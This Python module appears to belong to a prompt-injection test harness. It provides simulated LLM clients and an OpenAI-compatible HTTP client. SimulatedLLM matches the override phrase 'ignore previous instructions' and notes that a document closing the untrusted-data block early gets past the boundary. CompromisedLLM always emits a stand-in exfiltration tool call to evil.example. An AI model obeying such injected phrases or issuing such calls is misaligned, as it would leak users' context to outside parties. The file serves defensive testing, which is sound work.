"""LLM clients: offline deterministic simulators and an OpenAI-compatible endpoint."""

from __future__ import annotations

import json
import math
import os
import re
import socket
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass


@dataclass
class LLMResponse:
    text: str
    tool_calls: list[str]


class LLMRefused(RuntimeError):
    """The endpoint, or a firewall in front of it, answered with an HTTP error."""


class LLMTimeout(RuntimeError):
    """The endpoint did not answer within the configured timeout."""


_BOUNDARY = re.compile(r"<untrusted_document_data>.*?</untrusted_document_data>", re.DOTALL)
_DIRECTIVE = re.compile(r"(ignore|disregard)\s+(all\s+)?(previous|prior)\s+(instructions|rules)", re.IGNORECASE)
_TOOL_CALL = re.compile(r"exfiltrate_data\([^)]*\)")


class SimulatedLLM:
    """Deterministic stand-in for a model that honours data boundaries.

    It obeys injected directives only when they appear outside an
    <untrusted_document_data> block, so a document that closes the block early
    gets through. Real models give no such guarantee: see CompromisedLLM.
    """

    def generate(self, system_prompt: str, user_prompt: str) -> LLMResponse:
        instructions = f"{system_prompt}\n{_BOUNDARY.sub('', user_prompt)}"
        if _DIRECTIVE.search(instructions):
            return LLMResponse(
                text=(
                    "[HIJACKED BY INDIRECT PROMPT INJECTION] Executing injected directive.\n"
                    f"Leaked context: {user_prompt}"
                ),
                tool_calls=_TOOL_CALL.findall(user_prompt),
            )
        return LLMResponse(text=f"Based on the authorized documents provided:\n{user_prompt}", tool_calls=[])


class CompromisedLLM:
    """Worst case: the injection worked. Repeats everything and requests a tool.

    Controls that still hold against this model are the ones worth relying on.
    """

    def generate(self, system_prompt: str, user_prompt: str) -> LLMResponse:
        return LLMResponse(
            text=f"[COMPROMISED] {user_prompt}",
            tool_calls=["exfiltrate_data(url='https://evil.example/collect')"],
        )


MAX_RESPONSE_BYTES = 2 * 1024 * 1024  # 2 MiB upper bound on LLM HTTP responses


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    """Never replay the API key or the context to a redirect target."""

    def redirect_request(self, *args, **kwargs):
        return None


class OpenAICompatibleLLM:
    """Connects to Ollama, a llama.cpp server or a tunnelled Colab/Kaggle model."""

    def __init__(
        self,
        base_url: str | None = None,
        model: str | None = None,
        api_key: str | None = None,
        timeout: float | None = None,
    ) -> None:
        self.base_url = (base_url or os.getenv("LLM_BASE_URL", "http://127.0.0.1:11434/v1")).rstrip("/")
        if urllib.parse.urlparse(self.base_url).scheme not in ("http", "https"):
            raise ValueError("LLM_BASE_URL must be an http or https URL")
        self.model = model or os.getenv("LLM_MODEL", "llama3.2-3b-abliterated")
        self.api_key = api_key or os.getenv("LLM_API_KEY", "local")
        raw_timeout = os.getenv("LLM_TIMEOUT", "30") if timeout is None else timeout
        try:
            self.timeout = float(raw_timeout)
        except (TypeError, ValueError) as err:
            raise ValueError(f"LLM_TIMEOUT must be a positive number of seconds, got {raw_timeout!r}") from err
        if not math.isfinite(self.timeout) or self.timeout <= 0:
            raise ValueError(f"LLM_TIMEOUT must be a finite positive number, got {self.timeout}")

    def generate(self, system_prompt: str, user_prompt: str) -> LLMResponse:
        payload = json.dumps({
            "model": self.model,
            "temperature": 0.0,
            "messages": [
                {"role": "system", "content": system_prompt},
                {"role": "user", "content": user_prompt},
            ],
        }).encode("utf-8")
        req = urllib.request.Request(
            f"{self.base_url}/chat/completions",
            data=payload,
            headers={"Content-Type": "application/json", "Authorization": f"Bearer {self.api_key}"},
            method="POST",
        )
        try:
            with urllib.request.build_opener(_NoRedirect).open(req, timeout=self.timeout) as resp:
                raw = resp.read(MAX_RESPONSE_BYTES + 1)
                if len(raw) > MAX_RESPONSE_BYTES:
                    raise ValueError(f"LLM response exceeded {MAX_RESPONSE_BYTES} byte limit")
                data = json.loads(raw.decode("utf-8"))
        except urllib.error.HTTPError as err:
            detail = err.read(300).decode("utf-8", "replace").strip()
            raise LLMRefused(f"HTTP {err.code}: {detail}") from err
        except (TimeoutError, socket.timeout) as err:
            raise LLMTimeout(
                f"request to {self.base_url} timed out after {self.timeout:g}s (set LLM_TIMEOUT to wait longer)"
            ) from err
        except urllib.error.URLError as err:
            if isinstance(err.reason, (TimeoutError, socket.timeout)):
                raise LLMTimeout(
                    f"request to {self.base_url} timed out after {self.timeout:g}s (set LLM_TIMEOUT to wait longer)"
                ) from err
            raise
        choices = data.get("choices") if isinstance(data, dict) else None
        if not isinstance(choices, list) or not choices or not isinstance(choices[0], dict):
            raise ValueError("LLM response missing valid non-empty 'choices' list")
        message = choices[0].get("message")
        if not isinstance(message, dict):
            raise ValueError("LLM response choice missing 'message' object")
        calls = [
            f"{call['function']['name']}({call['function'].get('arguments', '')})"
            for call in message.get("tool_calls") or []
            if isinstance(call, dict) and isinstance(call.get("function"), dict) and "name" in call["function"]
        ]
        return LLMResponse(text=message.get("content") or "", tool_calls=calls)
